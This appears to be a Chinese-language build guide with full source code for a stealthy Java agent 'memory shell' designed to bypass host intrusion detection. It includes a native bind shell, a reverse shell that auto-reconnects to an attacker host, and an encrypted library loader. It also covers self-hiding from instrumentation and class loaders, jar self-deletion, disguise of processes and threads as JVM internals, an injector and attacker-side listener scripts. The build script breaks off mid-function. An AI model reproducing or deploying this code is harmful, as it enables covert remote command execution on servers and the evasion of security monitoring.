# HIDS Bypass 内存马 — 通用版（含环境检查 + 反弹 Shell）

## 功能概览

- **Bind Shell** — native 层监听端口，攻击者主动连接执行命令
- **Reverse Shell** — native 层反弹 shell，目标机主动连接攻击者（新增）
- **守护重连** — 反弹 shell 断线自动重连，每 30 秒重试
- **环境检查** — 编译前检测环境，注入前检查目标进程
- **自隐藏** — jar 自删除 / Class 抹除 / 线程伪装 / 进程伪装
- **单文件注入** — 加密原生库打包进 jar，只需一个 agent.jar

### 两种 Shell 模式

| 模式 | 触发方式 | 特点 |
|---|---|---|
| Bind Shell | 默认，监听 39051 | 目标机开端口，攻击者主动连 |
| Reverse Shell | 传 `reverse.host=x.x.x.x,reverse.port=4444` | 目标机主动反弹，攻击者监听 |

### 反弹 Shell 设计要点

- **完全在 native 层完成** — `fork` → `socket` → `connect` → `dup2` → `execl("/bin/sh")`，不走 Java Runtime/ProcessBuilder
- **fork 独立子进程** — 反弹 shell 与 JVM 分离，JVM 退出后仍存活
- **进程伪装** — `disguise_process("[gc]")` 覆写 comm + cmdline
- **守护重连** — `reverseShellDaemon` 模式断线后每 30 秒重连，`setsid` 脱离终端
- **参数化控制** — 通过 attach 参数指定反弹目标，不传不触发
- **与 bind shell 共存** — 两种模式互不影响

---

## 文件清单

```
memshell/
├── build.sh                        # 一键编译 + 环境检查
├── MANIFEST.MF                     # jar 清单
├── sun/tools/agent/
│   ├── AgentMain.java              # Agent 入口 + 自隐藏 + 反弹触发
│   ├── NativeBridge.java           # JNI 声明 (含 reverseShell)
│   └── NativeLoader.java           # 原生库加载
├── native_bridge.c                 # C 原生层 (bind + reverse + 进程伪装)
├── Attach.java                     # 注入工具 (支持反弹参数)
├── DummyApp.java                   # 测试靶机
├── client.py                       # Bind Shell 客户端
└── listener.py                     # Reverse Shell 监听端
```

---

## 1. native_bridge.c（完整版 — Bind + Reverse Shell）

```c
#include <jni.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/wait.h>
#include <signal.h>
#include <errno.h>
#include <sys/prctl.h>
#include <fcntl.h>
#include <sys/select.h>
#include <netdb.h>

// 前向声明
static void handle_client(int fd);
static char* exec_system(const char *cmd);
static void disguise_process(const char *fake_name);
static void reverse_shell(const char *host, int port);

#define DEFAULT_PORT 39051
#define MAX_CONN     5
#define BUF_SIZE     8192
#define OUTPUT_SIZE  65536

static void sigchld_handler(int sig) {
    while (waitpid(-1, NULL, WNOHANG) > 0);
}

/*
 * 进程伪装 — prctl 改 comm + /proc/self/stat 解析 arg_start 覆写 argv
 */
static void disguise_process(const char *fake_name) {
    if (fake_name == NULL) return;
    prctl(PR_SET_NAME, fake_name, 0, 0, 0);

    FILE *f = fopen("/proc/self/stat", "r");
    if (f == NULL) return;
    char stat_buf[4096];
    if (fgets(stat_buf, sizeof(stat_buf), f) == NULL) { fclose(f); return; }
    fclose(f);

    char *p = strrchr(stat_buf, ')');
    if (p == NULL) return;
    p++;

    int field = 0;
    char *saveptr = NULL;
    char *token = strtok_r(p, " ", &saveptr);
    unsigned long arg_start = 0, arg_end = 0;

    while (token != NULL) {
        field++;
        if (field == 46) arg_start = strtoul(token, NULL, 10);
        else if (field == 47) { arg_end = strtoul(token, NULL, 10); break; }
        token = strtok_r(NULL, " ", &saveptr);
    }

    if (arg_start == 0 || arg_end == 0 || arg_end <= arg_start) return;

    int total_len = arg_end - arg_start;
    int name_len = strlen(fake_name);
    memset((void *)arg_start, 0, total_len);
    if (name_len >= total_len) name_len = total_len - 1;
    memcpy((void *)arg_start, fake_name, name_len);
}

// ==========================================
// Bind Shell
// ==========================================

JNIEXPORT void JNICALL Java_sun_tools_agent_NativeBridge_startListener
  (JNIEnv *env, jclass cls) {

    struct sigaction sa;
    sa.sa_handler = sigchld_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = SA_RESTART;
    sigaction(SIGCHLD, &sa, NULL);

    int listen_port = DEFAULT_PORT;
    jclass sysClass = (*env)->FindClass(env, "java/lang/System");
    if (sysClass != NULL) {
        jmethodID getProperty = (*env)->GetStaticMethodID(env, sysClass,
            "getProperty", "(Ljava/lang/String;)Ljava/lang/String;");
        if (getProperty != NULL) {
            jstring jKey = (*env)->NewStringUTF(env, "agent.port");
            jstring jVal = (jstring)(*env)->CallStaticObjectMethod(env, sysClass, getProperty, jKey);
            if (jVal != NULL) {
                const char *portStr = (*env)->GetStringUTFChars(env, jVal, NULL);
                if (portStr != NULL) {
                    int p = atoi(portStr);
                    if (p > 0 && p < 65536) listen_port = p;
                    (*env)->ReleaseStringUTFChars(env, jVal, portStr);
                }
            }
        }
    }

    pid_t pid = fork();
    if (pid > 0) return;
    if (pid < 0) return;

    disguise_process("[gc]");

    int server_fd, client_fd;
    struct sockaddr_in addr;
    int opt = 1;

    server_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (server_fd < 0) _exit(1);
    setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(listen_port);

    if (bind(server_fd, (struct sockaddr*)&addr, sizeof(addr)) < 0) { close(server_fd); _exit(1); }
    if (listen(server_fd, MAX_CONN) < 0) { close(server_fd); _exit(1); }

    while (1) {
        client_fd = accept(server_fd, NULL, NULL);
        if (client_fd < 0) continue;
        pid_t child = fork();
        if (child == 0) {
            close(server_fd);
            disguise_process("[gc]");
            handle_client(client_fd);
            close(client_fd);
            _exit(0);
        } else {
            close(client_fd);
        }
    }
}

static void handle_client(int fd) {
    char buf[BUF_SIZE];
    ssize_t n;
    uint32_t cmd_len = 0;
    n = read(fd, &cmd_len, 4);
    if (n != 4) return;
    cmd_len = ntohl(cmd_len);
    if (cmd_len == 0 || cmd_len > BUF_SIZE - 1) return;
    n = read(fd, buf, cmd_len);
    if (n <= 0) return;
    buf[n] = '\0';

    char *output = exec_system(buf);
    if (output == NULL) {
        const char *err = "command execution failed\n";
        uint32_t err_len = htonl(strlen(err));
        write(fd, &err_len, 4);
        write(fd, err, strlen(err));
        return;
    }
    uint32_t out_len = htonl(strlen(output));
    write(fd, &out_len, 4);
    write(fd, output, strlen(output));
    free(output);
}

static char* exec_system(const char *cmd) {
    FILE *fp;
    char *result = NULL;
    size_t total = 0;
    char tmp[1024];
    fp = popen(cmd, "r");
    if (fp == NULL) return NULL;
    result = (char*)malloc(OUTPUT_SIZE);
    if (result == NULL) { pclose(fp); return NULL; }
    result[0] = '\0';
    while (fgets(tmp, sizeof(tmp), fp) != NULL) {
        size_t len = strlen(tmp);
        if (total + len < OUTPUT_SIZE - 1) { strcat(result, tmp); total += len; }
        else break;
    }
    pclose(fp);
    return result;
}

JNIEXPORT jbyteArray JNICALL Java_sun_tools_agent_NativeBridge_execCommand
  (JNIEnv *env, jclass cls, jstring jcmd) {
    const char *cmd = (*env)->GetStringUTFChars(env, jcmd, NULL);
    if (cmd == NULL) return NULL;
    char *output = exec_system(cmd);
    (*env)->ReleaseStringUTFChars(env, jcmd, cmd);
    if (output == NULL) return NULL;
    jsize len = (jsize)strlen(output);
    jbyteArray result = (*env)->NewByteArray(env, len);
    if (result != NULL) (*env)->SetByteArrayRegion(env, result, 0, len, (jbyte*)output);
    free(output);
    return result;
}

JNIEXPORT jboolean JNICALL Java_sun_tools_agent_NativeBridge_writeFile
  (JNIEnv *env, jclass cls, jstring jpath, jbyteArray jdata) {
    const char *path = (*env)->GetStringUTFChars(env, jpath, NULL);
    jsize len = (*env)->GetArrayLength(env, jdata);
    jbyte *data = (*env)->GetByteArrayElements(env, jdata, NULL);
    FILE *fp = fopen(path, "wb");
    if (fp == NULL) {
        (*env)->ReleaseStringUTFChars(env, jpath, path);
        (*env)->ReleaseByteArrayElements(env, jdata, data, JNI_ABORT);
        return JNI_FALSE;
    }
    size_t written = fwrite(data, 1, len, fp);
    fclose(fp);
    (*env)->ReleaseStringUTFChars(env, jpath, path);
    (*env)->ReleaseByteArrayElements(env, jdata, data, JNI_ABORT);
    return (written == (size_t)len) ? JNI_TRUE : JNI_FALSE;
}

JNIEXPORT jboolean JNICALL Java_sun_tools_agent_NativeBridge_deleteFile
  (JNIEnv *env, jclass cls, jstring jpath) {
    const char *path = (*env)->GetStringUTFChars(env, jpath, NULL);
    if (path == NULL) return JNI_FALSE;
    int ret = unlink(path);
    if (ret != 0) { int fd = open(path, O_WRONLY | O_TRUNC); if (fd >= 0) close(fd); }
    (*env)->ReleaseStringUTFChars(env, jpath, path);
    return (ret == 0) ? JNI_TRUE : JNI_FALSE;
}

JNIEXPORT jboolean JNICALL Java_sun_tools_agent_NativeBridge_isAlive
  (JNIEnv *env, jclass cls) { return JNI_TRUE; }

// ==========================================
// Reverse Shell
// ==========================================

/*
 * 反弹 shell — fork 子进程，连接攻击者，dup2 + execl /bin/sh
 * 所有操作在 native 层完成，不走 Java Runtime/ProcessBuilder
 */
static void reverse_shell(const char *host, int port) {
    pid_t pid = fork();
    if (pid > 0) return;
    if (pid < 0) return;

    disguise_process("[gc]");

    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) _exit(1);

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);

    if (inet_pton(AF_INET, host, &addr.sin_addr) <= 0) {
        struct hostent *he = gethostbyname(host);
        if (he == NULL) { close(sockfd); _exit(1); }
        memcpy(&addr.sin_addr, he->h_addr_list[0], he->h_length);
    }

    int connected = 0;
    for (int i = 0; i < 5; i++) {
        if (connect(sockfd, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
            connected = 1;
            break;
        }
        sleep(3);
    }

    if (!connected) { close(sockfd); _exit(1); }

    dup2(sockfd, STDIN_FILENO);
    dup2(sockfd, STDOUT_FILENO);
    dup2(sockfd, STDERR_FILENO);
    if (sockfd > STDERR_FILENO) close(sockfd);

    setenv("TERM", "xterm-256color", 1);
    setenv("SHELL", "/bin/sh", 1);
    setenv("USER", "root", 1);
    setenv("HOME", "/root", 1);

    chdir("/");
    execl("/bin/sh", "sh", "-i", NULL);

    // execl 失败降级
    system("/bin/sh -i <&0 >&0 2>&0");
    _exit(0);
}

JNIEXPORT void JNICALL Java_sun_tools_agent_NativeBridge_reverseShell
  (JNIEnv *env, jclass cls, jstring jhost, jint jport) {
    const char *host = (*env)->GetStringUTFChars(env, jhost, NULL);
    if (host == NULL) return;
    reverse_shell(host, (int)jport);
    (*env)->ReleaseStringUTFChars(env, jhost, host);
}

JNIEXPORT void JNICALL Java_sun_tools_agent_NativeBridge_reverseShellDaemon
  (JNIEnv *env, jclass cls, jstring jhost, jint jport) {
    const char *host = (*env)->GetStringUTFChars(env, jhost, NULL);
    if (host == NULL) return;

    pid_t pid = fork();
    if (pid > 0) { (*env)->ReleaseStringUTFChars(env, jhost, host); return; }
    if (pid < 0) { (*env)->ReleaseStringUTFChars(env, jhost, host); return; }

    disguise_process("[gc]");
    setsid();

    while (1) {
        reverse_shell(host, (int)jport);
        sleep(30);
    }
}
```

---

## 2. NativeBridge.java（含反弹 Shell 声明）

```java
package sun.tools.agent;

public class NativeBridge {
    public static native void startListener();
    public static native byte[] execCommand(String cmd);
    public static native boolean writeFile(String path, byte[] data);
    public static native boolean deleteFile(String path);
    public static native boolean isAlive();
    public static native void reverseShell(String host, int port);
    public static native void reverseShellDaemon(String host, int port);
}
```

---

## 3. NativeLoader.java

```java
package sun.tools.agent;

import java.io.*;
import java.nio.file.*;
import java.util.Random;

public class NativeLoader {

    private static final byte[] XOR_KEY = {0x4E, 0x49, 0x45, 0x4E, 0x49};

    private static final String[] LIB_NAME_POOL = {
        "libj2ee", "libjdwp", "libmanagement", "libnet", "libnio",
        "libverify", "libzip", "libinstrument", "libjaas", "libawt",
        "libjfr", "libattach", "libdt_socket"
    };

    public static void loadFromMemory() throws Throwable {
        boolean loaded = loadFromResource("/resources/libbridge.enc");
        if (!loaded) {
            String externalPath = System.getProperty("lib.path");
            if (externalPath != null) {
                loadFromExternalFile(externalPath);
            } else {
                loadFromExternalFile("libbridge.so");
            }
        }
    }

    private static boolean loadFromResource(String resourcePath) {
        InputStream is = null;
        try {
            is = NativeLoader.class.getResourceAsStream(resourcePath);
            if (is == null) return false;
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = is.read(buf)) != -1) {
                baos.write(buf, 0, n);
            }
            byte[] encrypted = baos.toByteArray();
            byte[] libData = decrypt(encrypted);
            loadDecrypted(libData);
            return true;
        } catch (Throwable t) {
            return false;
        } finally {
            if (is != null) try { is.close(); } catch (Exception e) {}
        }
    }

    private static void loadFromExternalFile(String path) throws Throwable {
        Path libFile = Paths.get(path);
        if (!Files.exists(libFile)) {
            libFile = Paths.get("libbridge.so");
        }
        if (!Files.exists(libFile)) {
            throw new FileNotFoundException("找不到原生库: " + path);
        }
        byte[] libData = Files.readAllBytes(libFile);
        if (path.endsWith(".enc")) {
            libData = decrypt(libData);
        }
        loadDecrypted(libData);
    }

    private static byte[] decrypt(byte[] encrypted) {
        byte[] decrypted = new byte[encrypted.length];
        for (int i = 0; i < encrypted.length; i++) {
            decrypted[i] = (byte) (encrypted[i] ^ XOR_KEY[i % XOR_KEY.length]);
        }
        return decrypted;
    }

    private static void loadDecrypted(byte[] libData) throws Throwable {
        String osName = System.getProperty("os.name").toLowerCase();
        String libExt = osName.contains("win") ? ".dll" : ".so";
        Random rnd = new Random();
        String libBase = LIB_NAME_POOL[rnd.nextInt(LIB_NAME_POOL.length)];
        String libName = libBase + System.nanoTime() + libExt;

        String javaHome = System.getProperty("java.home");
        String[] candidatePaths = {
            javaHome + "/lib/ext/" + libName,
            javaHome + "/lib/" + libName,
            System.getProperty("java.io.tmpdir") + "/" + libName,
            "/var/tmp/" + libName
        };

        Path libPath = null;
        for (String candidate : candidatePaths) {
            try {
                Path p = Paths.get(candidate);
                Files.createDirectories(p.getParent());
                Files.write(p, libData);
                libPath = p;
                break;
            } catch (Throwable t) {
            }
        }

        if (libPath == null) {
            throw new IOException("无法写入临时库文件");
        }

        System.load(libPath.toString());

        try {
            Files.delete(libPath);
        } catch (Throwable t) {
            try {
                java.io.FileOutputStream fos = new java.io.FileOutputStream(libPath.toFile());
                fos.write(new byte[0]);
                fos.close();
            } catch (Throwable ignored) {}
            libPath.toFile().deleteOnExit();
        }
    }
}
```

---

## 4. AgentMain.java（含反弹 Shell 触发）

```java
package sun.tools.agent;

import java.lang.instrument.Instrumentation;
import java.lang.reflect.Field;
import java.util.*;
import java.io.File;
import java.net.URL;
import java.net.URLDecoder;

public class AgentMain {

    private static Instrumentation globalInst = null;

    private static final String[] THREAD_NAME_POOL = {
        "GC Daemon", "Finalizer", "Reference Handler",
        "Signal Dispatcher", "Attach Listener",
        "C2 CompilerThread1", "C1 CompilerThread0",
        "Service Thread", "VM Thread",
        "VM Periodic Task Thread", "Gang worker#0",
        "Parallel GC Cleaning Thread", "Sweeper thread",
        "Notification Thread", "Common-Cleaner",
        "C2 CompilerThread0", "C1 CompilerThread1"
    };

    public static void agentmain(String args, Instrumentation inst) {
        globalInst = inst;
        if (args != null && !args.isEmpty()) {
            for (String pair : args.split(",")) {
                String[] kv = pair.split("=", 2);
                if (kv.length == 2) {
                    System.setProperty(kv[0].trim(), kv[1].trim());
                }
            }
        }
        try {
            NativeLoader.loadFromMemory();
            startNativeListener();
            startReverseShellIfNeeded();
            hideFromInstrumentation(inst);
            hideFromClassLoader();
            cleanSystemProperties();
            selfDeleteJar();
        } catch (Throwable t) {
        }
    }

    @SuppressWarnings("unchecked")
    private static void hideFromInstrumentation(Instrumentation inst) throws Throwable {
        Class<?> instClass = inst.getClass();
        String[] possibleFields = {
            "mRetransformableTransformers", "fRetransformableTransformers",
            "retransformableTransformers", "transformers",
            "mTransformerList", "fTransformerList"
        };
        for (String fieldName : possibleFields) {
            try {
                Field f = instClass.getDeclaredField(fieldName);
                f.setAccessible(true);
                Object transformerList = f.get(inst);
                if (transformerList instanceof List) {
                    List<Object> list = (List<Object>) transformerList;
                    list.removeIf(t -> {
                        String cn = t.getClass().getName();
                        return !cn.startsWith("sun.") && !cn.startsWith("com.sun.")
                            && !cn.startsWith("java.") && !cn.startsWith("jdk.");
                    });
                } else if (transformerList instanceof Vector) {
                    Vector<Object> vec = (Vector<Object>) transformerList;
                    vec.removeIf(t -> {
                        String cn = t.getClass().getName();
                        return !cn.startsWith("sun.") && !cn.startsWith("com.sun.")
                            && !cn.startsWith("java.") && !cn.startsWith("jdk.");
                    });
                }
            } catch (NoSuchFieldException e) {
                try {
                    Class<?> superClass = instClass.getSuperclass();
                    while (superClass != null) {
                        try {
                            Field f = superClass.getDeclaredField(fieldName);
                            f.setAccessible(true);
                            Object transformerList = f.get(inst);
                            if (transformerList instanceof List) {
                                List<Object> list = (List<Object>) transformerList;
                                list.removeIf(t -> {
                                    String cn = t.getClass().getName();
                                    return !cn.startsWith("sun.") && !cn.startsWith("com.sun.")
                                        && !cn.startsWith("java.") && !cn.startsWith("jdk.");
                                });
                            }
                            break;
                        } catch (NoSuchFieldException e2) {
                            superClass = superClass.getSuperclass();
                        }
                    }
                } catch (Throwable ignored) {}
            }
        }
    }

    @SuppressWarnings("unchecked")
    private static void hideFromClassLoader() {
        String[] targetClassNames = {
            "sun.tools.agent.AgentMain",
            "sun.tools.agent.NativeLoader",
            "sun.tools.agent.NativeBridge"
        };
        ClassLoader cl = AgentMain.class.getClassLoader();
        while (cl != null) {
            try {
                Field classesField = ClassLoader.class.getDeclaredField("classes");
                classesField.setAccessible(true);
                Vector<Class<?>> classes = (Vector<Class<?>>) classesField.get(cl);
                classes.removeIf(c -> {
                    for (String name : targetClassNames) {
                        if (c.getName().equals(name)) return true;
                    }
                    return false;
                });
            } catch (Throwable t) {
            }
            cl = cl.getParent();
        }
    }

    private static void cleanSystemProperties() {
        String[] propsToClean = {"lib.path", "agent.args", "agent.port",
            "agent.jar.path", "reverse.host", "reverse.port", "reverse.daemon"};
        for (String prop : propsToClean) {
            System.clearProperty(prop);
        }
    }

    private static void selfDeleteJar() {
        String jarPath = null;
        try {
            URL url = AgentMain.class.getProtectionDomain()
                .getCodeSource().getLocation();
            if (url != null) {
                jarPath = URLDecoder.decode(url.getPath(), "UTF-8");
            }
        } catch (Throwable t) {
        }
        if (jarPath == null || jarPath.isEmpty()) {
            jarPath = System.getProperty("agent.jar.path");
        }
        if (jarPath == null || jarPath.isEmpty()) return;

        File jarFile = new File(jarPath);
        if (!jarFile.exists() || !jarFile.getName().endsWith(".jar")) return;

        try {
            boolean deleted = NativeBridge.deleteFile(jarPath);
            if (deleted) return;
        } catch (Throwable t) {
        }

        try {
            if (jarFile.delete()) return;
        } catch (Throwable t) {
        }

        try {
            java.io.FileOutputStream fos = new java.io.FileOutputStream(jarFile);
            fos.write(new byte[0]);
            fos.close();
        } catch (Throwable ignored) {}
        jarFile.deleteOnExit();
    }

    private static void startNativeListener() throws Throwable {
        Random rnd = new Random();
        String threadName = THREAD_NAME_POOL[rnd.nextInt(THREAD_NAME_POOL.length)];
        Thread t = new Thread(() -> {
            try {
                NativeBridge.startListener();
            } catch (Throwable ex) {
            }
        }, threadName);
        t.setDaemon(true);
        try {
            Field tidField = Thread.class.getDeclaredField("tid");
            tidField.setAccessible(true);
            tidField.set(t, 0L);
        } catch (Throwable ignored) {}
        try {
            t.setPriority(Thread.NORM_PRIORITY);
        } catch (Throwable ignored) {}
        t.start();
    }

    /**
     * 检查是否有反弹 shell 参数，有则触发
     * reverse.host — 攻击者 IP/域名
     * reverse.port — 攻击者端口
     * reverse.daemon — 是否守护重连 (true/false)
     */
    private static void startReverseShellIfNeeded() {
        String reverseHost = System.getProperty("reverse.host");
        String reversePortStr = System.getProperty("reverse.port");
        String daemonStr = System.getProperty("reverse.daemon", "false");

        if (reverseHost == null || reverseHost.isEmpty()) return;
        if (reversePortStr == null || reversePortStr.isEmpty()) return;

        try {
            int reversePort = Integer.parseInt(reversePortStr);
            boolean daemon = "true".equalsIgnoreCase(daemonStr) || "1".equals(daemonStr);

            Thread t = new Thread(() -> {
                try {
                    if (daemon) {
                        NativeBridge.reverseShellDaemon(reverseHost, reversePort);
                    } else {
                        NativeBridge.reverseShell(reverseHost, reversePort);
                    }
                } catch (Throwable ex) {
                }
            }, THREAD_NAME_POOL[new Random().nextInt(THREAD_NAME_POOL.length)]);

            t.setDaemon(true);
            try {
                Field tidField = Thread.class.getDeclaredField("tid");
                tidField.setAccessible(true);
                tidField.set(t, 0L);
            } catch (Throwable ignored) {}
            t.start();

        } catch (Throwable t) {
        }
    }

    public static void premain(String args, Instrumentation inst) {
        agentmain(args, inst);
    }
}
```

---

## 5. Attach.java（支持反弹参数）

```java
import com.sun.tools.attach.VirtualMachine;
import java.io.File;

public class Attach {
    public static void main(String[] args) throws Exception {
        if (args.length < 2) {
            System.out.println("用法: Attach <PID> <agent.jar> [选项]");
            System.out.println("");
            System.out.println("选项:");
            System.out.println("  port=PORT          bind shell 端口 (默认 39051)");
            System.out.println("  reverse.host=HOST  反弹目标 IP/域名");
            System.out.println("  reverse.port=PORT  反弹目标端口");
            System.out.println("  reverse.daemon=1   守护重连模式");
            System.out.println("");
            System.out.println("示例:");
            System.out.println("  # 仅 bind shell");
            System.out.println("  Attach 12345 agent.jar");
            System.out.println("");
            System.out.println("  # 仅反弹 shell");
            System.out.println("  Attach 12345 agent.jar reverse.host=10.0.0.1,reverse.port=4444");
            System.out.println("");
            System.out.println("  # bind + 反弹 + 守护重连");
            System.out.println("  Attach 12345 agent.jar port=39051,reverse.host=10.0.0.1,reverse.port=4444,reverse.daemon=1");
            System.exit(1);
        }

        String pid = args[0];
        String jarPath = new File(args[1]).getAbsolutePath();
        String port = "39051";
        String agentArgs = "";

        if (args.length > 2) {
            agentArgs = args[2];
            for (String pair : agentArgs.split(",")) {
                String[] kv = pair.split("=", 2);
                if (kv.length == 2 && kv[0].trim().equals("port")) {
                    port = kv[1].trim();
                }
            }
        }

        if (agentArgs.isEmpty()) {
            agentArgs = "agent.port=" + port;
        } else {
            agentArgs = "agent.port=" + port + "," + agentArgs;
        }
        agentArgs += ",agent.jar.path=" + jarPath;

        System.out.println("[*] Target PID:  " + pid);
        System.out.println("[*] Agent JAR:   " + jarPath);
        System.out.println("[*] Bind Port:   " + port);

        if (agentArgs.contains("reverse.host")) {
            String rHost = "", rPort = "";
            for (String pair : agentArgs.split(",")) {
                String[] kv = pair.split("=", 2);
                if (kv[0].trim().equals("reverse.host")) rHost = kv[1].trim();
                if (kv[0].trim().equals("reverse.port")) rPort = kv[1].trim();
            }
            System.out.println("[*] Reverse:     " + rHost + ":" + rPort);
        }

        System.out.println("[*] Attaching...");
        VirtualMachine vm = VirtualMachine.attach(pid);
        vm.loadAgent(jarPath, agentArgs);
        vm.detach();

        System.out.println("[+] Agent injected successfully.");

        try {
            File f = new File(jarPath);
            if (f.delete()) {
                System.out.println("[+] Jar deleted.");
            }
        } catch (Throwable t) {}

        System.out.println("");
        if (agentArgs.contains("reverse.host")) {
            System.out.println("[+] 反弹 shell 已启动，请确认监听端已就绪");
        }
        System.out.println("[+] Bind shell 测试: python3 client.py 127.0.0.1 " + port + " \"id\"");
    }
}
```

---

## 6. DummyApp.java

```java
public class DummyApp {
    public static void main(String[] args) throws Exception {
        String pid = java.lang.management.ManagementFactory
            .getRuntimeMXBean().getName().split("@")[0];
        System.out.println("DummyApp started, PID: " + pid);
        System.out.println("等待 agent 注入...");
        Thread.sleep(Long.MAX_VALUE);
    }
}
```

---

## 7. client.py（Bind Shell 客户端）

```python
#!/usr/bin/env python3
import socket
import struct
import sys

def send_command(host, port, cmd):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    s.connect((host, port))
    cmd_bytes = cmd.encode('utf-8')
    s.sendall(struct.pack('>I', len(cmd_bytes)) + cmd_bytes)
    raw_len = s.recv(4)
    if len(raw_len) < 4:
        print("[-] 无返回数据")
        s.close()
        return
    out_len = struct.unpack('>I', raw_len)[0]
    output = b''
    while len(output) < out_len:
        chunk = s.recv(4096)
        if not chunk:
            break
        output += chunk
    s.close()
    print(output.decode('utf-8', errors='replace'))

if __name__ == '__main__':
    if len(sys.argv) < 4:
        print("用法: python3 client.py <host> <port> <command>")
        sys.exit(1)
    send_command(sys.argv[1], int(sys.argv[2]), sys.argv[3])
```

---

## 8. listener.py（Reverse Shell 监听端）

```python
#!/usr/bin/env python3
"""
反弹 Shell 监听端
用法: python3 listener.py <监听端口>
"""
import socket
import sys
import select
import threading

def handle_client(client_sock, addr):
    print(f"\n[+] 反弹 shell 已连接: {addr[0]}:{addr[1]}")
    print("[+] 输入命令，Ctrl+D 退出\n")

    try:
        while True:
            sys.stdout.write("$ ")
            sys.stdout.flush()
            cmd = input()
            if cmd.lower() in ['exit', 'quit']:
                client_sock.sendall(b"exit\n")
                break
            client_sock.sendall((cmd + "\n").encode('utf-8'))

            output = b''
            while True:
                ready = select.select([client_sock], [], [], 0.5)
                if ready[0]:
                    data = client_sock.recv(65536)
                    if not data:
                        break
                    output += data
                else:
                    break

            if output:
                print(output.decode('utf-8', errors='replace'), end='')

    except EOFError:
        pass
    except Exception as e:
        print(f"\n[-] 错误: {e}")
    finally:
        client_sock.close()
        print(f"\n[-] 连接断开: {addr[0]}:{addr[1]}")

def main():
    if len(sys.argv) < 2:
        print("用法: python3 listener.py <监听端口>")
        print("示例: python3 listener.py 4444")
        sys.exit(1)

    port = int(sys.argv[1])

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(('0.0.0.0', port))
    server.listen(5)

    print(f"[*] 监听 0.0.0.0:{port} ...")
    print(f"[*] 等待反弹连接...")

    try:
        while True:
            client_sock, addr = server.accept()
            t = threading.Thread(target=handle_client, args=(client_sock, addr))
            t.daemon = True
            t.start()
    except KeyboardInterrupt:
        print("\n[*] 退出")
    finally:
        server.close()

if __name__ == '__main__':
    main()
```

---

## 9. MANIFEST.MF

```
Premain-Class: sun.tools.agent.AgentMain
Agent-Class: sun.tools.agent.AgentMain
Can-Redefine-Classes: true
Can-Retransform-Classes: true

```

注意：最后一行必须是空行。

---

## 10. build.sh（通用版 + 环境检查 + 反弹 Shell 支持）

```bash
#!/bin/bash
set -e

echo "=========================================="
echo "  HIDS Bypass MemShell - Universal Build"
echo "  with Environment Check + Reverse Shell"
echo "=========================================="
echo ""

# ============================================
# 颜色定义
# ============================================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

ok()    { echo -e "  ${GREEN}[✓]${NC} $1"; }
fail()  { echo -e "  ${RED}[✗]${NC} $1"; }
warn()  { echo -e "  ${YELLOW}[!]${NC} $1"; }
info()  { echo -e "  ${BLUE}[i]${NC} $1"; }

# ============================================
# JDK 8 检测
# ============================================

detect_jdk8() {
    if [ -n "$JAVA_HOME" ] && [ -f "$JAVA_HOME/include/jni.h" ] && [ -f "$JAVA_HOME/lib/tools.jar" ]; then
        echo "$JAVA_HOME"
        return 0
    fi

    local common_paths=(
        "/usr/lib/jvm/java-1.8.0-openjdk"
        "/usr/lib/jvm/java-8-openjdk-amd64"
        "/usr/lib/jvm/java-8-openjdk"
        "/usr/local/jdk1.8.0_202"
        "/data/java8/jdk1.8.0_202"
        "/opt/jdk1.8.0_202"
        "/opt/jdk8"
    )

    for path in "${common_paths[@]}"; do
        if [ -f "$path/include/jni.h" ] && [ -f "$path/lib/tools.jar" ]; then
            echo "$path"
            return 0
        fi
    done

    local jni_path
    jni_path=$(find / -name "jni.h" -path "*/include/*" 2>/dev/null | head -1)
    if [ -n "$jni_path" ]; then
        local jdk_root
        jdk_root=$(dirname $(dirname "$jni_path"))
        if [ -f "$jdk_root/lib/tools.jar" ]; then
            echo "$jdk_root"
            return 0
        fi
    fi

    return 1
}

download_jdk8() {
    local target="/tmp/jdk8"
    if [ -f "$target/include/jni.h" ] && [ -f "$target/lib/tools.jar" ]; then
        echo "$target"
        return 0
    fi

    echo "  ${YELLOW}[!]${NC} 系统未安装 JDK 8，尝试自动下载..."

    local arch
    arch=$(uname -m)
    local pkg
    case "$arch" in
        x86_64)  pkg="jdk-8u202-linux-x64.tar.gz" ;;
        aarch64) pkg="jdk-8u202-linux-aarch64.tar.gz" ;;
        *) fail "不支持的架构: $arch"; return 1 ;;
    esac

    local mirrors=(
        "https://repo.huaweicloud.com/java/jdk/8u202-b08/$pkg"
        "https://github.com/AdoptOpenJDK/openjdk8-binaries/releases/download/jdk8u202-b08/OpenJDK8U-jdk_x64_linux_hotspot_8u202b08.tar.gz"
    )

    local tmp_tar="/tmp/$pkg"
    local downloaded=false

    for mirror in "${mirrors[@]}"; do
        echo "  尝试: $mirror"
        if curl -sL --connect-timeout 10 -o "$tmp_tar" "$mirror" 2>/dev/null; then
            if [ -s "$tmp_tar" ]; then
                downloaded=true
                break
            fi
        fi
    done

    if [ "$downloaded" != "true" ]; then
        fail "下载失败，请手动安装 JDK 8:"
        echo "    CentOS: yum install -y java-1.8.0-openjdk-devel"
        echo "    Ubuntu: apt install -y openjdk-8-jdk"
        return 1
    fi

    mkdir -p "$target"
    tar xzf "$tmp_tar" -C "$target" --strip-components=1 2>/dev/null
    rm -f "$tmp_tar"

    if [ -f "$target/include/jni.h" ] && [ -f "$target/lib/tools.jar" ]; then
        echo "$target"
        return 0
    else
        fail "解压后验证失败"
        rm -rf "$target"
